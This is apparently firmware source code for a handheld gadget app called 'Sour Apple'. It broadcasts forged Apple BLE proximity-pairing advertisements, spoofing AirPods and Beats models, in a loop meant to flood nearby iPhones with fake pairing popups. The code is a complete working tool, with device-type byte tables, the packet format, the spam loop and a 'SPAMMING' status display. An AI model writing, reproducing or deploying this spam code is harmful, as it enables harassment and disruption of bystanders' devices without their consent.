// ============================================================================
// sour_apple.cpp — Apple BLE proximity pairing spam
// Cycles through Apple device types to trigger iOS popup notifications
// ============================================================================
#include "sour_apple.h"
#include "app.h"
#include "display.h"
#include "sound.h"
#include "ui_design.h"
#include "BLEDevice.h"

struct AppleDevice { const char* name; uint8_t t0; uint8_t t1; };
static const AppleDevice _DEVICES[] = {
  {"AirPods 1st Gen",  0x20, 0x02},
  {"AirPods 2nd Gen",  0x20, 0x0F},
  {"AirPods Pro",      0x20, 0x0A},
  {"AirPods Pro 2",    0xE0, 0x00},
  {"AirPods Max",      0xA0, 0x00},
  {"Beats Studio Bud", 0x2C, 0x10},
  {"Beats Flex",       0x20, 0x07},
  {"Beats Solo Pro",   0x01, 0x10},
  {"PowerBeats Pro",   0x00, 0x0B},
};
#define DEVICE_COUNT (sizeof(_DEVICES)/sizeof(_DEVICES[0]))

static bool        _running = false;
static uint8_t     _curDev  = 0;
static uint32_t    _count   = 0;
static BLEAdvertising* _adv = nullptr;

static void _buildAdvData(uint8_t t0, uint8_t t1) {
  // Apple proximity pairing manufacturer data
  // Format: [4C 00] [07] [13] [00] [T0 T1] [55] [00 x13]
  uint8_t mfr[25];
  mfr[0]=0x4C; mfr[1]=0x00;  // Apple company ID
  mfr[2]=0x07;                // type: proximity pairing
  mfr[3]=0x13;                // length: 19 bytes
  mfr[4]=0x00;                // status
  mfr[5]=t0;  mfr[6]=t1;     // device type
  mfr[7]=0x55;                // battery (all full)
  for(int i=8;i<25;i++) mfr[i]=0x00;

  BLEAdvertisementData data;
  std::string md((char*)mfr, 25);
  data.setManufacturerData(md);
  data.setFlags(0x1A);
  _adv->setAdvertisementData(data);
}

static void _drawUI() {
  tftFillRect(0,STATUS_BAR_H,SCREEN_WIDTH,SCREEN_HEIGHT-STATUS_BAR_H,COLOR_BLACK);
  drawAppHeader("SOUR APPLE");
  tftFillRect(0,STATUS_BAR_H+HEADER_H-2,SCREEN_WIDTH,2,RGB565(255,60,60));

  uint16_t cy=CONTENT_Y+10;
  display.setTextSize(1); display.setTextColor(TEXT_MUTED);
  display.setCursor(20,cy); display.print("Broadcasting:");
  cy+=14;
  display.setTextSize(2); display.setTextColor(_running?RGB565(255,80,80):TEXT_SECONDARY);
  display.setCursor(20,cy); display.print(_DEVICES[_curDev].name); cy+=24;

  display.setTextSize(1); display.setTextColor(TEXT_MUTED);
  display.setCursor(20,cy); display.print("Packets sent:"); cy+=14;
  display.setTextSize(2); display.setTextColor(TEXT_PRIMARY);
  char buf[12]; snprintf(buf,sizeof(buf),"%lu",_count);
  display.setCursor(20,cy); display.print(buf); cy+=28;

  // Status pill
  display.setTextSize(1);
  uint16_t sc=_running?RGB565(255,60,60):BG_SEPARATOR;
  display.fillRoundRect(20,cy,80,18,5,sc);
  display.setTextColor(_running?COLOR_WHITE:TEXT_MUTED);
  display.setCursor(30,cy+5); display.print(_running?"SPAMMING":"STOPPED"); cy+=28;

  display.setTextColor(TEXT_MUTED);
  display.setCursor(4,SCREEN_HEIGHT-12);
  display.print("MID=start/stop  ROT=device  DN=back");
  drawStatusBar();
}

static void _enter() {
  _running=false; _curDev=0; _count=0;
  // BLEDevice::init() called once globally in setup() — don't reinit here
  _adv=BLEDevice::getAdvertising();
  _adv->setMinInterval(0x20); _adv->setMaxInterval(0x20);
  _drawUI();
}

static void _update(BtnEvent e) {
  if(e==BTN_DN_TAP||e==BTN_BACK){ if(_running){_adv->stop();_running=false;} appExit(); return; }
  if(e==BTN_MID_TAP) {
    _running=!_running;
    if(!_running) _adv->stop();
    soundClick(); _drawUI(); return;
  }
  if(e==BTN_ENC_CW)  { _curDev=(_curDev+1)%DEVICE_COUNT; _drawUI(); return; }
  if(e==BTN_ENC_CCW) { _curDev=(_curDev+DEVICE_COUNT-1)%DEVICE_COUNT; _drawUI(); return; }

  // Spam loop when running
  if(_running) {
    _buildAdvData(_DEVICES[_curDev].t0, _DEVICES[_curDev].t1);
    _adv->start(); delay(80); _adv->stop(); delay(20);
    _count++;
    // Cycle to next device every 20 packets
    if(_count%20==0) { _curDev=(_curDev+1)%DEVICE_COUNT; _drawUI(); }
    else {
      // Just update count
      tftFillRect(20,CONTENT_Y+52,200,22,COLOR_BLACK);
      display.setTextSize(2); display.setTextColor(TEXT_PRIMARY);
      char buf[12]; snprintf(buf,sizeof(buf),"%lu",_count);
      display.setCursor(20,CONTENT_Y+52); display.print(buf);
    }
  }
}

static void _exit(){ if(_adv&&_running){_adv->stop();_running=false;} }
const App appSourApple={"Sour Apple",_enter,_update,_exit};
